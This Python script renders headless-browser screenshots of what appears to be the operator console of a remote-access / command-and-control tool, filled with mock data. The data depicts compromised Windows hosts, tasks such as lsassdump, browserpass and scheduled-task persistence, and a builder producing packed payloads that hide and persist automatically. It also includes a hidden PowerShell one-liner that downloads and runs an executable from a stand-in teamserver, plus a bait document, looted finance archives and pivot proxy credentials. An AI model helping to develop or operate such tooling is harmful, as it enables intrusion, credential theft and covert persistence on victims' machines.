# -*- coding: utf-8 -*-
"""用 Edge headless 对 console.html 做真渲染截图。

做法：生成一份离线预览副本 —— 隐藏登录层、把 api() 打桩成假数据，
这样各页签的 load* 函数都能拿到数据，纯前端渲染，不发任何真实请求。
产物写到 tools/_shots/。
"""
import io, os, subprocess

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC = os.path.join(ROOT, "yitian", "server", "console.html")
OUT = os.path.join(ROOT, "tools", "_shots")
EDGE = r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"

MOCK = r"""
<script>
(function(){
  /* ---------- 1. 假会话 ---------- */
  var HOSTS = [
    ["DESKTOP-8FK2QJ", "admin", "10.20.3.11"],
    ["WIN-SRV-2019",   "SYSTEM","10.20.3.12"],
    ["ABBY-PC",        "abby",  "10.20.3.17"],
    ["财务部-03",      "zhang.li","10.20.3.21"],
    ["DEV-LAPTOP",     "dev",   "10.20.3.24"],
    ["OA-SERVER",      "svc_oa","10.20.3.30"],
    ["HR-PC-07",       "hr01",  "10.20.3.33"],
    ["BACKUP-01",      "backup","10.20.3.41"],
    ["研发-王工",      "wang",  "10.20.3.55"]
  ];
  S.token = "mock";
  S.sessions = HOSTS.map(function (h, i) {
    return {
      id: "sess" + i + "-aaaa-bbbb-cccc-dddddddddddd",
      hostname: h[0], username: h[1], ip: h[2],
      os: "Windows 10 Pro 19045",
      transport: i % 3 === 0 ? "http" : "tcp",
      alive: i < 7, parent_id: i === 4 ? "x" : null, meta: {lang: "cs"}
    };
  });
  S.cur = S.sessions[1].id;
  S.fsPath = "C:\\";
  S.fsHome = "C:\\";

  var TASKS = [];
  var CMDS = ["sysinfo", "ls C:\\Users", "screenshot", "persist schtask",
              "portscan 10.20.0.0/24", "browserpass", "lsassdump", "netstat",
              "avscan", "regread HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"];
  for (var k = 18; k >= 1; k--) {
    var st = k % 7 === 0 ? 3 : (k % 4 === 0 ? 1 : 2);
    TASKS.push({
      id: k, cmd: CMDS[k % CMDS.length], session_id: S.sessions[k % 9].id,
      status: st, created: 1765000000 + k * 61
    });
  }

  var OUT_TEXT =
    "hostname   : WIN-SRV-2019\nusername   : SYSTEM\ndomain     : WORKGROUP\n" +
    "os         : Windows Server 2019 Standard (19045)\narch       : x64\n" +
    "pid        : 4812\nintegrity  : System\n" +
    "antivirus  : Windows Defender（实时保护 已关闭）\n" +
    "uptime     : 3d 14h 22m\ncwd        : C:\\Windows\\System32";

  /* ---------- 2. api 打桩（函数声明是全局属性，可直接覆盖） ---------- */
  window.api = async function (path, opt) {
    var p = String(path);
    if (p.indexOf("/api/sessions") === 0) return {sessions: S.sessions};
    if (p.indexOf("/api/stats") === 0) return {sessions: 9, alive: 7, tasks: 24};
    if (p.indexOf("/api/tasks") === 0) return {tasks: TASKS};
    if (p.indexOf("/api/task/") === 0) return {status: 2, output: OUT_TEXT};
    if (p.indexOf("/api/payloads") === 0) return {payloads: [
      {name: "yj_01.exe", size: 130457, lang: "cs", mtime: 1765000000},
      {name: "yj_02.exe", size: 130457, lang: "cs", mtime: 1765000100},
      {name: "yj_linux.py", size: 61440, lang: "linux", mtime: 1765000200},
      {name: "yj_03.apk", size: 37888, lang: "apk", mtime: 1765000300}
    ]};
    if (p.indexOf("/api/hosts") === 0) return {hosts: [
      {ip: "203.0.113.10", label: "203.0.113.10（公网 teamserver）"},
      {ip: "127.0.0.1", label: "127.0.0.1（本机测试）"}
    ]};
    if (p.indexOf("/api/bait") === 0) return {files: [
      {name: "劳动合同.docx", size: 28416}
    ]};
    if (p.indexOf("/api/loot") === 0) return {loot: [
      {name: "WIN-SRV-2019_sysinfo_20261216.zip", size: 204800,
       mtime: 1765000000, dir: false},
      {name: "财务部-03_文档打包_20261216.zip", size: 48231904,
       mtime: 1765000100, dir: false}
    ]};
    if (p.indexOf("/api/ls") === 0) return {path: "C:\\", entries: [
      {name: "Users", dir: true, size: 0, mtime: "2026-12-16 09:21"},
      {name: "Windows", dir: true, size: 0, mtime: "2026-12-16 09:22"},
      {name: "Program Files", dir: true, size: 0, mtime: "2026-12-16 09:23"},
      {name: "ProgramData", dir: true, size: 0, mtime: "2026-12-16 09:24"},
      {name: "inetpub", dir: true, size: 0, mtime: "2026-12-16 09:25"},
      {name: "Temp", dir: true, size: 0, mtime: "2026-12-16 09:26"},
      {name: "backup_2026.sql", dir: false, size: 48231904, mtime: "2026-12-16 09:27"},
      {name: "财务台账_2026Q4.xlsx", dir: false, size: 1048576, mtime: "2026-12-16 09:28"}
    ]};
    if (p.indexOf("/api/pivot") === 0) return {
      target: S.cur, port: 1080, bind: "0.0.0.0",
      user: "yj_9f2c1a", pass: "Kx8#mQ2vRt"
    };
    return {};
  };

  /* ---------- 3. 静态区域 ---------- */
  $("login").style.display = "none";
  $("n-sess").textContent = "9";
  $("n-alive").textContent = "7";
  $("n-task").textContent = "24";
  setWsState("WS 已连接", "live");
  renderSessions();
  $("cur-hd").textContent = "SYSTEM@WIN-SRV-2019 · tcp · 10.20.3.12";
  term('<span class="cmd">&gt; sysinfo</span>');
  term(OUT_TEXT.replace(/&/g, "&amp;").replace(/</g, "&lt;"));
  term('<span class="ok">— 任务 #18 结束 —</span>');
  term('<span class="cmd">&gt; persist schtask</span>');
  term('<span class="sys">持久化已写入：\\Microsoft\\Windows\\Update\\YjHost</span>');
  term('<span class="cmd">&gt; ls C:\\Users</span>');
  term('Public/  Administrator/  Default/  zhang.li/  svc_backup/');

  $("events").innerHTML =
    '<div><span class="k">14:02:11</span> session_new SYSTEM@WIN-SRV-2019</div>' +
    '<div><span class="k">14:02:03</span> task_done #18 status=2</div>' +
    '<div><span class="k">14:01:55</span> task_new #18 sysinfo</div>' +
    '<div><span class="k">14:01:40</span> session_new abby@ABBY-PC</div>' +
    '<div><span class="k">14:00:12</span> session_lost 8f2a… timeout</div>';

  /* ---------- 4. 右栏构建结果 ---------- */
  $("build-out").innerHTML =
    '<div class="okline">✓ 已生成</div>' +
    '<div>yj_01.exe · 127.4 KB</div>' +
    '<div class="ok">✓ 已加壳 · 284.1 KB → 127.4 KB（44.8%）</div>' +
    '<div class="dim" style="font-size:11.5px">运行后自动执行: 自动隐藏 + 自动持久化(auto)</div>' +
    '<div style="margin-top:8px;padding:8px;border:1px solid var(--line);' +
    'border-radius:6px;background:var(--bg2)">' +
      '<div class="dim" style="font-size:11.5px;margin-bottom:4px">' +
      '目标机一行命令（下载即运行 · 10 分钟内有效 · 最多 3 次）</div>' +
      '<code id="b-ol" style="display:block;word-break:break-all;font-size:11.5px;' +
      'line-height:1.5">powershell -nop -w hidden -c "iwr http://203.0.113.10:18080/s/' +
      'a1b2c3d4e5 -OutFile $env:TEMP\\u.exe;start $env:TEMP\\u.exe"</code>' +
      '<div style="margin-top:6px;display:flex;gap:6px">' +
      '<button class="sm" id="b-olcopy">复制一行命令</button></div></div>' +
    '<div style="margin-top:6px;display:flex;gap:6px">' +
    '<button class="sm primary" id="b-dl">下载到本机</button>' +
    '<button class="sm" id="b-again">再生成一个</button></div>';

  /* ---------- 5. 压测回执（renderStressRows 需要真实结构） ---------- */
  window.__fillStress = function () {
    renderStressRows([
      {name: "SYSTEM@WIN-SRV-2019", tr: "tcp", task: 41, status: 2,
       text: "sent=184203  ops/s=3070  err=12"},
      {name: "abby@ABBY-PC", tr: "http", task: 42, status: 1,
       text: "等待 beacon 回执…"},
      {name: "dev@DEV-LAPTOP", tr: "tcp", task: 43, status: 3,
       text: "失败：目标不可达"}
    ]);
    $("st-sum").innerHTML = "进行中：还剩 4 台未回执（已回执的按 sec=60 自动停）…";
  };

  /* ---------- 6. 启动各页签的填充 ---------- */
  window.__fillAll = function () {
    renderFiles([
      {name: "Users", dir: true, size: 0, mtime: "2026-12-16 09:21"},
      {name: "Windows", dir: true, size: 0, mtime: "2026-12-16 09:22"},
      {name: "Program Files", dir: true, size: 0, mtime: "2026-12-16 09:23"},
      {name: "ProgramData", dir: true, size: 0, mtime: "2026-12-16 09:24"},
      {name: "inetpub", dir: true, size: 0, mtime: "2026-12-16 09:25"},
      {name: "backup_2026.sql", dir: false, size: 48231904, mtime: "2026-12-16 09:27"},
      {name: "财务台账_2026Q4.xlsx", dir: false, size: 1048576, mtime: "2026-12-16 09:28"}
    ]);
    $("fs-info").textContent = "7 项 · C:\\";
    $("fs-path").value = "C:\\";
    renderKinds();
    setDeliverKind("iso");
    syncDeliverFields();
  };
})();
</script>
"""


def shot(name, w, h, extra=""):
    tmp = os.path.join(OUT, "_preview.html")
    src = io.open(SRC, encoding="utf-8").read()
    inject = MOCK + ("<script>" + extra + "</script>\n" if extra else "")
    src = src.replace("</body>", inject + "</body>")
    io.open(tmp, "w", encoding="utf-8", newline="\n").write(src)
    png = os.path.join(OUT, name)
    if os.path.exists(png):
        os.remove(png)
    cmd = [EDGE, "--headless=new", "--disable-gpu", "--hide-scrollbars",
           "--force-device-scale-factor=1",
           "--window-size=%d,%d" % (w, h),
           "--screenshot=" + png,
           "--virtual-time-budget=3000",
           "file:///" + tmp.replace("\\", "/")]
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=90)
    ok = os.path.exists(png)
    print("%-26s %4dx%-4d %-4s %8d bytes" %
          (name, w, h, "OK" if ok else "FAIL",
           os.path.getsize(png) if ok else 0))
    if not ok:
        print((r.stderr or "")[-700:])


if __name__ == "__main__":
    if not os.path.isdir(OUT):
        os.makedirs(OUT)
    shot("01_1920_term.png", 1920, 1080, "__fillAll();")
    shot("02_1920_tasks.png", 1920, 1080,
         "__fillAll(); switchTab('tasks');")
    shot("03_1920_files.png", 1920, 1080,
         "__fillAll(); switchTab('files');")
    shot("04_1920_stress.png", 1920, 1080,
         "__fillAll(); switchTab('stress'); setTimeout(__fillStress, 60);")
    shot("05_1920_pivot.png", 1920, 1080,
         "__fillAll(); switchTab('pivot');")
    shot("06_1920_deliver.png", 1920, 1080,
         "__fillAll(); switchRTab('deliver');")
    shot("07_1280_term.png", 1280, 800, "__fillAll();")
    shot("08_1100_term.png", 1100, 760, "__fillAll();")
    shot("09_900_term.png", 900, 720, "__fillAll();")
    shot("10_1100_right.png", 1100, 760,
         "__fillAll(); $('r-toggle').click();")
